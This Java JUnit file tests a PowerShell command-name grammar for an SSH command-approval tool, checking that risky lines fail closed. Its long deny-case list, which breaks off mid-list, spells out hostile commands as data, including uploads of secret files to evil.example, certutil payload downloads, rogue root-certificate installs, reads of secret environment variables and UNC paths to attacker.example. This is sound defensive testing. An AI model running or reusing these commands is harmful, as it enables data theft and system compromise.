package io.github.jaeseongs95.opermand.ssh.platform;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatCode;

import io.github.jaeseongs95.opermand.domain.command.ApprovalSubject;
import io.github.jaeseongs95.opermand.domain.command.CommandLineAnalysis;
import io.github.jaeseongs95.opermand.domain.command.CommandNames;
import io.github.jaeseongs95.opermand.domain.command.Completeness;
import io.github.jaeseongs95.opermand.domain.command.NormalizedName;
import io.github.jaeseongs95.opermand.domain.command.RuleApprovalPolicy;
import io.github.jaeseongs95.opermand.domain.command.RuleLookup;
import io.github.jaeseongs95.opermand.domain.command.SourceContract;
import io.github.jaeseongs95.opermand.domain.command.SudoUse;
import io.github.jaeseongs95.opermand.domain.command.TargetRule;
import io.github.jaeseongs95.opermand.domain.command.WindowsPolicyName;
import io.github.jaeseongs95.opermand.domain.id.TargetId;
import io.github.jaeseongs95.opermand.domain.operation.DecisionReason;
import io.github.jaeseongs95.opermand.domain.target.ProfileAlias;
import io.github.jaeseongs95.opermand.domain.target.TargetConnection;
import io.github.jaeseongs95.opermand.domain.target.TargetOs;
import io.github.jaeseongs95.opermand.domain.target.Toggle;
import io.github.jaeseongs95.opermand.domain.text.CommandText;
import java.util.List;
import java.util.stream.Stream;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import io.github.jaeseongs95.opermand.testing.VeridgerCase;
import io.github.jaeseongs95.opermand.testing.VeridgerKind;

/**
 * The PowerShell command-line name grammar, against the cases of 2.x test/windows-command-line.test.mjs and test/multiline-commands.test.mjs. The checks of
 * grammar contract checks are written out here: a complete line names its programs
 * and every name is a comparison key, an unknown construct is incomplete and not an exception, the answer depends on the text only, and a name is accepted or
 * refused as an answer.
 */
@VeridgerKind("SEC")
class WindowsCommandLineGrammarTest {

    private static final CommandLineAnalysis NOTHING_KNOWN = new CommandLineAnalysis(List.of(), Completeness.INCOMPLETE, SudoUse.NO_SUDO);

    private final WindowsCommandLineGrammar grammar = new WindowsCommandLineGrammar();

    /** A line the grammar reads completely and the names (comparison keys) it must find, in the order it finds them. */
    private record Reads(String line, List<String> names) {
    }

    private static Reads reads(String line, String... names) {
        return new Reads(line, List.of(names));
    }

    private CommandLineAnalysis analyze(String line) {
        return grammar.analyze(new CommandText(line));
    }

    private void assertReadsCompletely(List<Reads> cases) {
        for (Reads expected : cases) {
            CommandLineAnalysis analysis = analyze(expected.line());
            assertThat(analysis.isComplete()).as(expected.line()).isTrue();
            assertThat(analysis.names()).as(expected.line()).containsExactlyElementsOf(expected.names());
            assertThat(analysis.sudo()).as(expected.line()).isEqualTo(SudoUse.NO_SUDO);
        }
    }

    private void assertIncomplete(List<String> lines) {
        for (String line : lines) {
            assertThat(analyze(line).isComplete()).as(line).isFalse();
        }
    }

    // ---- the grammar contract checks ----

    @VeridgerCase("SSH_PORTAL-TC-SEC-0737")
    @Test
    @DisplayName("grammar contract: a complete line names at least one program and every name is a comparison key")
    void completeLinesNameTheirPrograms() {
        List<String> completeCommands = List.of("whoami.exe /user", "Microsoft.PowerShell.Utility\\Get-Date -Format \"yyyy-MM-dd\"",
            "& 'C:/Program Files/Tool.EXE' 'owner''s data'", "whoami.exe | hostname.exe; whoami.exe");
        for (String command : completeCommands) {
            CommandLineAnalysis analysis = analyze(command);
            assertThat(analysis.isComplete()).as(command).isTrue();
            assertThat(analysis.names()).as(command).isNotEmpty();
            for (String name : analysis.names()) {
                assertThat(grammar.normalize(name)).as(command + " -> " + name).isInstanceOf(NormalizedName.Accepted.class);
            }
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0738")
    @Test
    @DisplayName("grammar contract: what the grammar does not know is incomplete, not an exception, and the line is left to the full evaluation")
    void unsupportedLinesAreIncomplete() {
        List<String> unsupportedCommands = List.of("ls", "Get-Date", "$name arg", "whoami.exe |", "whoami.exe\n", "whoami.exe > out.txt", "whoami.exe `x", "& {whoami.exe}");
        for (String command : unsupportedCommands) {
            assertThatCode(() -> analyze(command)).as(command).doesNotThrowAnyException();
            assertThat(analyze(command).completeness()).as(command).isEqualTo(Completeness.INCOMPLETE);
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0739")
    @Test
    @DisplayName("grammar contract: the answer depends on the command text only")
    void theAnswerIsDeterministic() {
        List<String> commands = List.of("whoami.exe | hostname.exe", "& 'C:/Program Files/Tool.EXE' arg", "whoami.exe |", "ls");
        for (String command : commands) {
            CommandLineAnalysis first = analyze(command);
            analyze("whoami.exe '");
            analyze("hostname.exe; calc.exe");
            assertThat(analyze(command)).as(command).isEqualTo(first);
            assertThat(new WindowsCommandLineGrammar().analyze(new CommandText(command))).as(command + " by another instance").isEqualTo(first);
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0740")
    @Test
    @DisplayName("grammar contract: a name is accepted or refused as an answer; a refusal is not an exception")
    void namesAreAcceptedOrRefused() {
        for (String name : List.of("whoami.exe", "Microsoft.PowerShell.Utility\\Get-Date", "C:/Program Files/Tool.EXE", "C:\\Windows\\System32\\cmd.exe", "tool.cmd")) {
            assertThat(grammar.normalize(name)).as(name).isInstanceOf(NormalizedName.Accepted.class);
        }
        for (String name : List.of("", "ls", "Get-Date", " git.exe", "git.exe ", "C:\\a:stream.exe", "C:\\" + "가".repeat(171) + ".exe", "C:\\a\\..\\whoami.exe",
            "whoami" + (char) 0x2019 + ".exe")) {
            assertThat(grammar.normalize(name)).as(name).isInstanceOf(NormalizedName.Rejected.class);
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0741")
    @Test
    @DisplayName("grammar contract: the grammar states the operating system whose shell it reads (platform windows)")
    void thePlatformIsStated() {
        assertThat(grammar.platform().wire()).isEqualTo("windows");
    }

    // ---- 2.x cases ----

    @VeridgerCase("SSH_PORTAL-TC-SEC-0742")
    @Test
    @DisplayName("a static whole-line name is recognised and its case is normalised (6 inputs of windows-command-line.test.mjs:245)")
    void staticNamesAreRecognisedAndCaseFolded() {
        List<Reads> cases = List.of(
            reads("WHOAMI.EXE /user", "whoami.exe"),
            reads("Microsoft.PowerShell.Utility\\Get-Date -Format \"yyyy-MM-dd\"", "microsoft.powershell.utility\\get-date"),
            reads("& 'C:/Program Files/Tool.EXE' 'owner''s data'", "c:\\program files\\tool.exe"),
            reads("whoami.exe | Microsoft.PowerShell.Utility\\Select-Object -First 1; hostname.exe", "whoami.exe", "microsoft.powershell.utility\\select-object", "hostname.exe"),
            reads("whoami.exe '$env:NAME; $(literal)'", "whoami.exe"),
            reads("whoami.exe;", "whoami.exe"));
        assertThat(cases).hasSize(6);
        assertReadsCompletely(cases);
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0743")
    @Test
    @DisplayName("windowsPolicyName gives the comparison key of a path and of a module-qualified name")
    void policyNamesAreNormalised() {
        assertThat(grammar.normalize("C:/Program Files/Tool.EXE")).isInstanceOfSatisfying(NormalizedName.Accepted.class,
            accepted -> assertThat(accepted.name().key()).isEqualTo("c:\\program files\\tool.exe"));
        assertThat(grammar.normalize("Microsoft.PowerShell.Utility\\Get-Date")).isInstanceOfSatisfying(NormalizedName.Accepted.class,
            accepted -> assertThat(accepted.name().key()).isEqualTo("microsoft.powershell.utility\\get-date"));
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0744")
    @Test
    @DisplayName("the order of the names is the order they are found in and a repeated name (any case) is listed once")
    void namesKeepInsertionOrderWithoutDuplicates() {
        assertReadsCompletely(List.of(
            reads("whoami.exe; hostname.exe; whoami.exe", "whoami.exe", "hostname.exe"),
            reads("WHOAMI.EXE | whoami.exe", "whoami.exe"),
            reads("whoami.exe|hostname.exe", "whoami.exe", "hostname.exe"),
            reads("&whoami.exe", "whoami.exe"),
            reads("& 'whoami.exe' | & \"hostname.exe\" arg", "whoami.exe", "hostname.exe"),
            reads("C:\\Windows\\System32\\whoami.exe /all", "c:\\windows\\system32\\whoami.exe"),
            reads("whoami.exe 'a;b|c' \"d e\"", "whoami.exe"),
            reads("Microsoft.PowerShell.Utility\\Get-Date", "microsoft.powershell.utility\\get-date")));
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0745")
    @Test
    @DisplayName("PowerShell never uses sudo, and a line that names sudo is not a name of this grammar")
    void sudoIsNeverUsed() {
        CommandLineAnalysis analysis = analyze("sudo -n whoami.exe");
        assertThat(analysis.isComplete()).isFalse();
        assertThat(analysis.usesSudo()).isFalse();
        assertThat(analysis.sudo()).isEqualTo(SudoUse.NO_SUDO);
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0746")
    @Test
    @DisplayName("an incomplete or risky construct gives up the name approval (21 inputs of windows-command-line.test.mjs:245)")
    void incompleteOrRiskyConstructsAreIncomplete() {
        List<String> lines = List.of("ls", "Get-Date", "customFunction arg", "$name arg", "& $name", "& {whoami.exe}", "whoami.exe \"$env:USER\"", "whoami.exe $(hostname.exe)",
            "whoami.exe `x", "whoami.exe > out.txt", "whoami.exe --% %USER%", "whoami.exe |", "whoami.exe || hostname.exe", "whoami.exe && hostname.exe", "'C:\\tool.exe'",
            "function x {whoami.exe}; x", "whoami.exe @args", "whoami.exe # hidden", "whoami.exe 'closed'unquoted", "C:\\a\\..\\whoami.exe", "whoami.exe\n");
        assertThat(lines).as("the inputs of windows-command-line.test.mjs:245").hasSize(21);
        assertIncomplete(lines);
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0747")
    @Test
    @DisplayName("more incomplete shapes: a dangling or doubled separator, an unclosed quote, a bare call operator, a TAB (a control character)")
    void moreIncompleteShapes() {
        assertIncomplete(List.of("; whoami.exe", "whoami.exe;;", "whoami.exe ; | hostname.exe", "whoami.exe '", "whoami.exe \"abc", "&", "& ", "whoami.exe\t/all",
            "whoami.exe 'a'b", "whoami.exe (1)", "whoami.exe {x}", "whoami.exe [x]", "whoami.exe a,b", "whoami.exe a~b", "whoami.exe a&b"));
        CommandLineAnalysis found = analyze("whoami.exe | ls");
        assertThat(found.isComplete()).isFalse();
        assertThat(found.names()).containsExactly("whoami.exe");
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0748")
    @Test
    @DisplayName("text that is not a policy name is refused as an answer (the non-null names of windows-command-line.test.mjs:245)")
    void invalidPolicyNamesAreRefused() {
        for (String name : List.of("Get-Date", " git.exe", "git.exe ", "C:\\a:stream.exe", "C:\\" + "가".repeat(171) + ".exe")) {
            assertThat(grammar.normalize(name)).as(name).isInstanceOf(NormalizedName.Rejected.class);
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0749")
    @Test
    @DisplayName("a PowerShell Unicode quote anywhere gives up the whole name approval: no name, incomplete, no sudo (7 shapes x 7 quotes)")
    void curvedQuotesGiveUpEverything() {
        CommandLineAnalysis attack = analyze("whoami.exe 'ok" + (char) 0x2019 + "; calc.exe; #'");
        assertThat(attack).isEqualTo(NOTHING_KNOWN);
        int shapes = 0;
        for (String quote : List.of(Character.toString(0x2018), Character.toString(0x2019), Character.toString(0x201a), Character.toString(0x201b), Character.toString(0x201c), Character.toString(0x201d), Character.toString(0x201e))) {
            List<String> lines = List.of(quote + "whoami.exe" + quote, "C:/dir" + quote + "/tool.exe", "& 'C:/dir" + quote + "/tool.exe'", "whoami.exe bare" + quote + "argument",
                "whoami.exe " + quote + "argument" + quote, "whoami.exe 'mixed" + quote + "; calc.exe; #'", "whoami.exe \"mixed" + quote + "; calc.exe; #\"");
            assertThat(lines).hasSize(7);
            for (String line : lines) {
                assertThat(analyze(line)).as(line).isEqualTo(NOTHING_KNOWN);
                shapes++;
            }
        }
        assertThat(shapes).isEqualTo(49);
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0750")
    @Test
    @DisplayName("a name with a PowerShell Unicode quote is refused as a policy name (3 shapes x 7 quotes)")
    void policyNamesWithCurvedQuotesAreRefused() {
        for (String quote : List.of(Character.toString(0x2018), Character.toString(0x2019), Character.toString(0x201a), Character.toString(0x201b), Character.toString(0x201c), Character.toString(0x201d), Character.toString(0x201e))) {
            for (String name : List.of("whoami" + quote + ".exe", "C:/dir" + quote + "/tool.exe", "C:/dir/tool" + quote + ".exe")) {
                assertThat(grammar.normalize(name)).as(name).isInstanceOf(NormalizedName.Rejected.class);
            }
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0751")
    @Test
    @DisplayName("a line with plain quotes is still read: two names")
    void plainQuotesAreStillRead() {
        CommandLineAnalysis analysis = analyze("whoami.exe 'ok'; hostname.exe");
        assertThat(analysis.isComplete()).isTrue();
        assertThat(analysis.names()).containsExactly("whoami.exe", "hostname.exe");
        assertThat(analysis.usesSudo()).isFalse();
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0752")
    @Test
    @DisplayName("a multiline command never gives a partial name approval (3 PowerShell programs and 3 more lines of multiline-commands.test.mjs:105)")
    void multilineCommandsAreIncomplete() {
        List<String> lines = List.of(
            "$value = @'\n한글 $env:PATH 'literal'\n'@\n[Console]::Write($value)",
            "$value = @\"\r\n한글 `\"quoted`\"\r\n\"@\r\n[Console]::Write($value)",
            "\t[Console]::Write('first')\r\n[Console]::Write('second')\r\n",
            "whoami.exe\nwhoami.exe", "Microsoft.PowerShell.Utility\\Get-Date\n", "\r\nMicrosoft.PowerShell.Management\\Get-Location");
        assertThat(lines).hasSize(6);
        for (String line : lines) {
            CommandLineAnalysis analysis = analyze(line);
            assertThat(analysis.isComplete()).as(line).isFalse();
            assertThat(analysis.names()).as(line).isEmpty();
            assertThat(analysis.usesSudo()).as(line).isFalse();
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0753")
    @Test
    @DisplayName("dangerous PowerShell cmdlets, shell exec flags, and file-writing tool flags fail closed as INCOMPLETE")
    void dangerousCmdletsAndFlagsAreIncomplete() {
        List<String> unsafeLines = List.of(
            "Microsoft.PowerShell.Utility\\Invoke-Expression 'whoami.exe'",
            "Microsoft.PowerShell.Core\\Invoke-Command -ScriptBlock 'whoami.exe'",
            "Microsoft.PowerShell.Management\\Start-Process calc.exe",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest https://example.com -OutFile C:\\temp\\x.txt",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest https://example.com -OutF C:\\temp\\x.txt",
            "Microsoft.PowerShell.Utility\\Out-File -FilePath C:\\temp\\x.txt",
            "powershell.exe -Command 'whoami.exe'",
            "powershell.exe -Com whoami.exe",
            "powershell.exe -c 'whoami.exe'",
            "powershell.exe -EncodedCommand ZQBjAGgAbwA=",
            "powershell.exe -Encoded ZQBjAGgAbwA=",
            "powershell.exe -Enc ZQBjAGgAbwA=",
            "powershell.exe -file C:\\evil.ps1",
            "powershell.exe whoami.exe",
            "powershell.exe -NoProfile whoami.exe",
            "pwsh.exe -enc ZQBjAGgAbwA=",
            "pwsh.exe -ec ZQBjAGgAbwA=",
            "pwsh.exe whoami.exe",
            "cmd.exe /c whoami.exe",
            "cmd.exe /k whoami.exe",
            "cmd.exe whoami.exe",
            "wscript.exe script.vbs",
            "cscript.exe script.vbs",
            "mshta.exe https://example.com/a.hta",
            "git.exe diff --output=C:\\temp\\out.txt",
            "git.exe diff -o C:\\temp\\out.txt",
            "git.exe -c core.sshCommand=calc.exe status",
            "git.exe -C C:\\repo status",
            "git.exe config user.name evil",
            "git.exe diff --ext-diff",
            "curl.exe -o C:\\temp\\out.bin https://example.com",
            "curl.exe --output C:\\temp\\out.bin https://example.com",
            "curl.exe -sO https://example.com",
            "curl.exe -so C:\\out https://example.com",
            "curl.exe -sT C:\\secret https://example.com",
            "curl.exe -sK evil.cfg https://example.com",
            "curl.exe -4o C:\\out https://example.com",
            "curl.exe \"-#o\" C:\\pwn https://example.com",
            "curl.exe '-#O' https://example.com",
            "curl.exe -: https://example.com https://example.org",
            "curl.exe -s: https://example.com",
            "curl.exe -d secret https://example.com",
            "tar.exe -xf a.tar --to-command=cmd.exe",
            "tar.exe -xf a.tar",
            "tar.exe -cf out.tar in",
            "tar.exe -rf a.tar b",
            "tar.exe -uf a.tar b",
            "tar.exe -Af a.tar b",
            "tar.exe -Wf a.tar",
            "tar.exe xf a.tar",
            "tar.exe cf out.tar in",
            "tar.exe rf a.tar b",
            "tar.exe uf a.tar b",
            "tar.exe Af a.tar b",
            "tar.exe Wf a.tar",
            "tar.exe --extract -f a.tar",
            "tar.exe --create -f out.tar in",
            "tar.exe --append -f a.tar b",
            "tar.exe --update -f a.tar b",
            "tar.exe --concatenate -f a.tar b",
            "tar.exe --delete -f a.tar",
            "sort.exe -o C:\\temp\\sorted.txt C:\\temp\\in.txt",
            "certutil.exe -urlcache -f https://example.com/a.bin C:\\temp\\a.bin",
            "certutil.exe -decode in.b64 out.bin",
            "certutil.exe /decodehex in.hex out.bin",
            "certutil.exe /f -decode in out",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest https://example.com " + (char) 0x2013 + "OutFile C:\\temp\\x.txt",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest https://example.com " + (char) 0x2014 + "OutFile C:\\temp\\x.txt",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest https://example.com " + (char) 0x2015 + "OutFile C:\\temp\\x.txt",
            "git.exe --config=core.pager=cmd.exe status",
            "git.exe -u all status",
            "git.exe diff --ext",
            "curl.exe --stderr C:\\temp\\err.txt https://example.com",
            "curl.exe -Q 'rm /tmp/x' sftp://example.com",
            "curl.exe -sQ 'rm /tmp/x' sftp://example.com",
            "curl.exe --quote 'rm /tmp/x' sftp://example.com",
            "curl.exe -J https://example.com",
            "wget.exe https://example.com",
            "wget.exe -O C:\\temp\\x https://example.com",
            "rsync.exe C:\\src C:\\dst",
            "rsync.exe -av C:\\src C:\\dst",
            "uniq.exe C:\\temp\\in.txt C:\\temp\\out.txt",
            "uniq.exe -c C:\\temp\\in.txt C:\\temp\\out.txt",
            "tar.exe --to-comm=cmd.exe -xf a.tar",
            "sort.exe --compress-prog=cmd.exe C:\\temp\\in.txt",
            "sort.exe /OUTPUT C:\\temp\\out.txt C:\\temp\\in.txt",
            "sort.exe -- /OUTPUT C:\\temp\\out.txt C:\\temp\\in.txt",
            "sort.exe /OUT C:\\temp\\out.txt C:\\temp\\in.txt",
            "sort.exe /outp:C:\\temp\\out.txt C:\\temp\\in.txt",
            "sort.exe /output=C:\\temp\\out.txt C:\\temp\\in.txt",
            "sort.exe /oC:\\temp\\out.txt C:\\temp\\in.txt",
            "sed.exe -i 's/a/b/' C:\\temp\\f.txt",
            "sed.exe --in-place 's/a/b/' C:\\temp\\f.txt",
            "sed.exe '1w C:\\temp\\out.txt' C:\\temp\\f.txt",
            "sed.exe 's/a/b/e' C:\\temp\\f.txt",
            "sed.exe -e 's/a/b/w out.txt' C:\\temp\\f.txt",
            "awk.exe 'BEGIN{system(\"calc\")}'",
            "gawk.exe 'BEGIN{system(\"calc\")}'",
            "mawk.exe '{print > \"C:\\temp\\out.txt\"}' C:\\temp\\f.txt",
            "nawk.exe -f C:\\temp\\evil.awk C:\\temp\\f.txt",
            "find.exe C:\\temp -delete",
            "find.exe C:\\temp -DELETE",
            "find.exe C:\\temp -fprint C:\\temp\\out.txt",
            "find.exe C:\\temp -fprint0 C:\\temp\\out.txt",
            "find.exe C:\\temp -fprintf C:\\temp\\out.txt '%p'",
            "find.exe C:\\temp -fls C:\\temp\\out.txt",
            "find.exe C:\\temp -exec cmd.exe /c whoami.exe",
            "find.exe C:\\temp -ok cmd.exe /c whoami.exe",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -Method Post -InFile C:\\secret.txt -Uri https://evil.example",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -Me:Put -Uri https://evil.example",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -InFi C:\\secret.txt -Uri https://evil.example",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -Form 'k=v' -Uri https://evil.example",
            "Microsoft.PowerShell.Utility\\Invoke-RestMethod -Method Post -Body \"secret\" -Uri https://evil.example",
            "Microsoft.PowerShell.Utility\\Invoke-RestMethod -B 'payload' -Uri https://evil.example",
            "git.exe clean -fd",
            "git.exe rm -rf .",
            "git.exe reset HEAD~1",
            "git.exe checkout -- .",
            "git.exe push origin main",
            "git.exe clone https://example.com/repo C:\\temp\\out",
            "git.exe bundle create C:\\temp\\out.bundle HEAD",
            "git.exe init C:\\temp\\newrepo",
            "git.exe branch -D main",
            "git.exe --no-pager",
            "certutil.exe -encodehex C:\\temp\\in.txt C:\\temp\\out.hex",
            "certutil.exe /encodehex C:\\temp\\in.txt C:\\temp\\out.hex",
            "certutil.exe -addstore Root C:\\temp\\rogue.cer",
            "certutil.exe -delstore Root 1234",
            "certutil.exe -importpfx C:\\temp\\p.pfx",
            "certutil.exe -exportpfx My 1234 C:\\temp\\out.pfx",
            "certutil.exe -hashfile -f C:\\temp\\in.txt SHA256",
            "certutil.exe -hashfile -verify C:\\temp\\in.txt",
            "certutil.exe C:\\temp\\in.txt",
            "certutil.exe",
            "certutil.exe -store Root 0 C:\\temp\\out.cer",
            "certutil.exe /store Root 0 C:\\temp\\out.cer",
            "certutil.exe -verifystore Root 0 C:\\temp\\out.cer",
            "certutil.exe -store ldap:///CN=Root",
            "certutil.exe -verifystore ldap:///CN=Root",
            "certutil.exe -store http://example.com/root",
            "certutil.exe -store https://example.com/root",
            "certutil.exe -store file:///C:/Windows/win.ini",
            "certutil.exe -store:ldap:///CN=Root",
            "certutil.exe -store \\\\host\\share\\cert.cer",
            "certutil.exe -store //host/share/cert.cer",
            "certutil.exe -store \\/host/share/cert.cer",
            "certutil.exe -store /\\host\\share\\cert.cer",
            "certutil.exe -store a://example.com/x",
            "certutil.exe -store",
            "certutil.exe -? extra",
            "certutil.exe /? extra",
            "powershell.exe",
            "cmd.exe",
            "Microsoft.PowerShell.Utility\\Tee-Object C:\\temp\\out.txt",
            "Microsoft.PowerShell.Utility\\Export-Csv C:\\temp\\out.csv",
            "Microsoft.PowerShell.Utility\\Export-Clixml C:\\temp\\out.xml",
            "Microsoft.PowerShell.Management\\Set-Item C:\\temp\\out.txt value",
            "Microsoft.PowerShell.Management\\Set-ItemProperty HKCU:\\Software\\Test Name Val",
            "Microsoft.PowerShell.Management\\New-ItemProperty HKCU:\\Software\\Test Name Val",
            "Microsoft.PowerShell.Management\\Remove-ItemProperty HKCU:\\Software\\Test Name",
            "Microsoft.PowerShell.Management\\Clear-Item C:\\temp\\out.txt",
            "Microsoft.PowerShell.Management\\Clear-ItemProperty HKCU:\\Software\\Test Name",
            "Microsoft.PowerShell.Security\\Set-Acl C:\\temp\\out.txt",
            "Microsoft.PowerShell.Utility\\Unblock-File C:\\temp\\payload.exe",
            "BitsTransfer\\Start-BitsTransfer https://example.com/a C:\\temp\\a",
            "Storage\\Format-Volume -DriveLetter D",
            "Microsoft.PowerShell.Utility\\Measure-Command",
            "Microsoft.PowerShell.Management\\Test-ComputerSecureChannel -Repair",
            "WindowsUpdate\\Get-WindowsUpdateLog",
            "PKI\\Get-Certificate -Template User",
            "Dism\\Split-WindowsImage -ImagePath C:\\a.wim",
            "ConfigCI\\ConvertFrom-CIPolicy -XmlFilePath C:\\a.xml",
            "ProcessMitigations\\ConvertTo-ProcessMitigationPolicy -XmlFilePath C:\\a.xml",
            "Get-NetView\\Get-NetView -OutputDirectory C:\\temp",
            "Storage\\Get-StorageDiagnosticInfo -DestinationPath C:\\temp",
            "TroubleshootingPack\\Get-TroubleshootingPack -Path C:\\temp",
            "MsDtc\\Join-DtcDiagnosticResourceManager",
            "CustomModule\\Get-Date",
            "Microsoft.PowerShell.Management\\Test-Path -Credential admin C:\\temp",
            "Microsoft.PowerShell.Management\\Test-Path -Cr admin C:\\temp",
            "Microsoft.PowerShell.Management\\Test-Path -UseTransaction C:\\temp",
            "Microsoft.PowerShell.Management\\Test-Path -UseTx C:\\temp",
            "certutil.exe -store ' ldap:CN=Root'",
            "certutil.exe -store ' \\\\host\\share\\cert.cer'",
            "Microsoft.PowerShell.Management\\Get-Service -ComputerName remote-host",
            "Microsoft.PowerShell.Management\\Get-Service -Co localhost -Name EventLog",
            "Microsoft.PowerShell.Management\\Get-Service -Com localhost",
            "Microsoft.PowerShell.Management\\Get-Service -Comp localhost",
            "Microsoft.PowerShell.Management\\Get-Service -Co:localhost",
            "Microsoft.PowerShell.Management\\Get-Service -OutVariable leaked",
            "Microsoft.PowerShell.Management\\Get-Service -ov leaked",
            "Microsoft.PowerShell.Management\\Get-Service -",
            "Microsoft.PowerShell.Management\\Get-Process -Cn remote-host",
            "Microsoft.PowerShell.Management\\Get-Process -Co localhost",
            "Microsoft.PowerShell.Management\\Get-Content -C admin C:\\temp\\a.txt",
            "Microsoft.PowerShell.Management\\Test-Path -C admin C:\\temp",
            "Microsoft.PowerShell.Core\\Get-Module -PSSession s",
            "Microsoft.PowerShell.Core\\Get-Module -CimSession s",
            "Microsoft.PowerShell.Core\\Get-Module -CimResourceUri http://example.com/wsman",
            "Microsoft.PowerShell.Core\\Get-Module -CimNamespace root/cimv2",
            "Microsoft.PowerShell.Core\\Get-Module -CimN root/cimv2",
            "certutil.exe -store attacker.example\\Root",
            "certutil.exe /store 10.0.0.1\\Root",
            "certutil.exe -verifystore attacker.example\\Root",
            "certutil.exe /verifystore localhost\\Root 0",
            "certutil.exe -store attacker.example/Root",
            "certutil.exe -store ''",
            "Microsoft.PowerShell.Management\\Test-Path \\\\attacker.example\\share\\x",
            "Microsoft.PowerShell.Management\\Test-Path -Path:\\\\attacker.example\\share\\x",
            "Microsoft.PowerShell.Management\\Test-Path -Path=\\\\attacker.example\\share\\x",
            "Microsoft.PowerShell.Management\\Test-Path \\\\?\\UNC\\attacker.example\\share\\x",
            "Microsoft.PowerShell.Management\\Test-Path \\\\.\\pipe\\spoolss",
            "Microsoft.PowerShell.Management\\Test-Path Microsoft.PowerShell.Core\\FileSystem::\\\\attacker.example\\share\\x",
            "Microsoft.PowerShell.Management\\Test-Path file://attacker.example/share/x",
            "Microsoft.PowerShell.Management\\Get-Content \\/attacker.example/share/x",
            "Microsoft.PowerShell.Management\\Get-Content /\\attacker.example\\share\\x",
            "Microsoft.PowerShell.Management\\Get-ChildItem //attacker.example/share",
            "Microsoft.PowerShell.Utility\\Get-FileHash \\/attacker.example/share/x",
            "tar.exe -tf \\\\attacker.example\\share\\a.tar",
            "tar.exe -tf\\\\attacker.example\\share\\a.tar",
            "tar.exe --file=\\\\attacker.example\\share\\a.tar -t",
            "findstr.exe foo \\\\attacker.example\\share\\a.txt",
            "findstr.exe /F:\\\\attacker.example\\share\\list.txt foo bar",
            "findstr.exe '/D:C:\\temp;\\\\attacker.example\\share' foo a.txt",
            "findstr.exe 'C:\\temp;\\\\attacker.example\\share' foo a.txt",
            "git.exe status --help",
            "git.exe log --help",
            "git.exe diff --help",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -UseDefaultCredentials -Uri http://example.com/",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -Used -Uri http://example.com/",
            "Microsoft.PowerShell.Utility\\Invoke-RestMethod -ProxyUseDefaultCredentials -Uri http://example.com/",
            "Microsoft.PowerShell.Utility\\Invoke-RestMethod -ProxyU -Uri http://example.com/",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -Credential admin -Uri https://example.com/",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -Cr admin -Uri https://example.com/",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -ProxyCredential admin -Uri https://example.com/",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -ProxyC admin -Uri https://example.com/",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -UseBasicParsing -Uri file:///C:/Windows/win.ini",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -Uri:file:///C:/Windows/win.ini",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -Uri ftp://example.com/a",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -Uri \\\\host\\share\\a",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -- file:///C:/Windows/win.ini",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -Uri",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -TimeoutSec",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -UseBasicParsing:1 https://example.com",
            "Microsoft.PowerShell.Utility\\Invoke-WebRequest -Uri https://example.com -Uri https://example.org",
            "curl.exe -H '@C:\\Windows\\win.ini' https://example.com",
            "curl.exe --header '@C:\\Windows\\win.ini' https://example.com",
            "curl.exe --header='@C:\\Windows\\win.ini' https://example.com",
            "curl.exe -sH'@C:\\Windows\\win.ini' https://example.com",
            "curl.exe file:///C:/Windows/win.ini",
            "curl.exe gopher://127.0.0.1:6379/_FLUSHALL",
            "curl.exe -- file:///C:/Windows/win.ini",
            "git.exe help status",
            "git.exe help -- status",
            "git.exe --paginate status",
            "git.exe log --paginate",
            "git.exe log -Oorderfile",
            "git.exe diff C:\\a.txt C:\\b.txt",
            "git.exe diff -- a.txt b.txt",
            "git.exe diff -- sub/a.txt sub/b.txt",
            "git.exe diff a.txt -- b.txt",
            "Microsoft.PowerShell.Management\\Get-ChildItem Env:",
            "Microsoft.PowerShell.Management\\Get-Content Env:\\OPERMAND_SECRET",
            "Microsoft.PowerShell.Management\\Get-Content 'Env:\\OPERMAND_SECRET'",
            "Microsoft.PowerShell.Management\\Get-ChildItem Variable:",
            "Microsoft.PowerShell.Management\\Get-ChildItem Cert:\\CurrentUser\\My",
            "Microsoft.PowerShell.Management\\Get-ItemProperty -Path Registry::HKEY_LOCAL_MACHINE\\Software",
